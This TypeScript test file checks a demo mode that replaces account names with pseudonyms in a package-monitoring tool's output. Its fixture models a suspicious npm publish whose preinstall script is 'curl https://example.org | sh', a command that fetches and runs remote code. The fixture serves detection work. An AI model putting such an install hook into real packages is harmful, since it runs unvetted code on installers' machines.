// Public demonstration mode: account names leave the server as pseudonyms (src/api/demo.ts).

import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { pseudonym, pseudonymise } from '../src/api/demo.ts';

const card = () => ({
  event: { seq: 7, package: 'left-pad', rev: '3-abc', deleted: false },
  stage1: { features: [{ id: 'rate_package', lane: 'temporal', weight: 2, value: 3 }] },
  stage2: {
    kind: 'publish',
    versions: ['1.0.1'],
    features: [
      { id: 'publisher_new', lane: 'publisher', weight: 2, value: 'mallory', detail: { previous: 'alice', versions: ['1.0.1'] } },
      { id: 'maintainers_added', lane: 'maintainers', weight: 1, value: ['mallory', 'bob'] },
      { id: 'install_script_added', lane: 'manifest', weight: 2.5, value: 'preinstall' },
    ],
    evidence: {
      registry: {
        maintainers: ['alice', 'mallory'],
        versions: [{ version: '1.0.1', publisher: { name: 'mallory', emailDomain: 'example.org', trusted: null }, maintainers: ['alice', 'mallory'], scripts: { preinstall: 'curl https://example.org | sh  # by mallory' } }],
        previous: { publisher: { name: 'alice', emailDomain: 'example.com' }, maintainers: ['alice'] },
        history: { publishers: { 'user:alice': { count: 12, last: '2026-01-01' }, 'trusted:github': { count: 2 } } },
        timeline: { publishers: ['user:alice', 'user:alice', 'trusted:github', 'user:mallory'] },
        repository: 'https://github.com/alice/left-pad',
      },
    },
  },
});

describe('public demonstration mode', () => {
  it('a pseudonym is stable, has the form of the database function and does not show the name', () => {
    assert.equal(pseudonym('alice'), pseudonym('alice'));
    assert.notEqual(pseudonym('alice'), pseudonym('bob'));
    assert.match(pseudonym('alice'), /^user-[0-9a-f]{10}$/);
    // sha256('alice') starts with 2bd806c97f: the same label as select pseudonym('alice')
    assert.equal(pseudonym('alice'), 'user-2bd806c97f');
  });

  it('every place that holds an account name gets the pseudonym', () => {
    const out = pseudonymise(card());
    const a = pseudonym('alice');
    const m = pseudonym('mallory');
    const reg = out.stage2.evidence.registry;
    assert.deepEqual(reg.maintainers, [a, m]);
    assert.equal(reg.versions[0]!.publisher.name, m);
    assert.deepEqual(reg.versions[0]!.maintainers, [a, m]);
    assert.equal(reg.previous.publisher.name, a);
    assert.deepEqual(Object.keys(reg.history.publishers), [`user:${a}`, 'trusted:github']);
    assert.deepEqual(reg.timeline.publishers, [`user:${a}`, `user:${a}`, 'trusted:github', `user:${m}`]);
    assert.equal(out.stage2.features[0]!.value, m);
    assert.equal((out.stage2.features[0]!.detail as { previous: string }).previous, a, 'the same name inside a feature detail');
    assert.deepEqual(out.stage2.features[1]!.value, [m, pseudonym('bob')]);
  });

  it('nothing else changes: package, versions, domains, scripts, repository, other features', () => {
    const out = pseudonymise(card());
    assert.equal(out.event.package, 'left-pad');
    assert.deepEqual(out.stage2.versions, ['1.0.1']);
    assert.deepEqual((out.stage2.features[0]!.detail as { versions: string[] }).versions, ['1.0.1']);
    assert.equal(out.stage2.evidence.registry.versions[0]!.publisher.emailDomain, 'example.org');
    assert.equal(out.stage2.evidence.registry.versions[0]!.scripts.preinstall, 'curl https://example.org | sh  # by mallory', 'a longer text that contains a name is not rewritten');
    assert.equal(out.stage2.evidence.registry.repository, 'https://github.com/alice/left-pad');
    assert.deepEqual(out.stage2.features[2], { id: 'install_script_added', lane: 'manifest', weight: 2.5, value: 'preinstall' });
    assert.deepEqual(out.stage1, card().stage1);
    assert.equal(JSON.stringify(out).includes('"mallory"'), false, 'no name is left as a whole value');
  });

  it('a package or a feature called like an account keeps its name', () => {
    const out = pseudonymise({ package: 'alice', id: 'alice', maintainers: ['alice'], note: 'alice' });
    assert.equal(out.package, 'alice');
    assert.equal(out.id, 'alice');
    assert.deepEqual(out.maintainers, [pseudonym('alice')]);
    assert.equal(out.note, pseudonym('alice'));
  });

  it('the input is not changed, and an answer without names is returned as it is', () => {
    const input = card();
    const copy = structuredClone(input);
    pseudonymise(input);
    assert.deepEqual(input, copy);
    const plain = { items: [{ seq: 1, package: 'left-pad' }], next_before: null, n: 3, ok: true };
    assert.equal(pseudonymise(plain), plain);
    assert.equal(pseudonymise(null), null);
    assert.deepEqual(pseudonymise(['user:', '', { maintainers: [''], publisher: { name: '' }, added: 'not a list' }]), ['user:', '', { maintainers: [''], publisher: { name: '' }, added: 'not a list' }]);
  });

  it('a list of maintainer sets (GET /packages/{name}/maintainers)', () => {
    const out = pseudonymise([{ observed_at: 't', maintainers: ['alice', 'bob'], added: ['bob'], removed: [] }]);
    assert.deepEqual(out, [{ observed_at: 't', maintainers: [pseudonym('alice'), pseudonym('bob')], added: [pseudonym('bob')], removed: [] }]);
  });
});
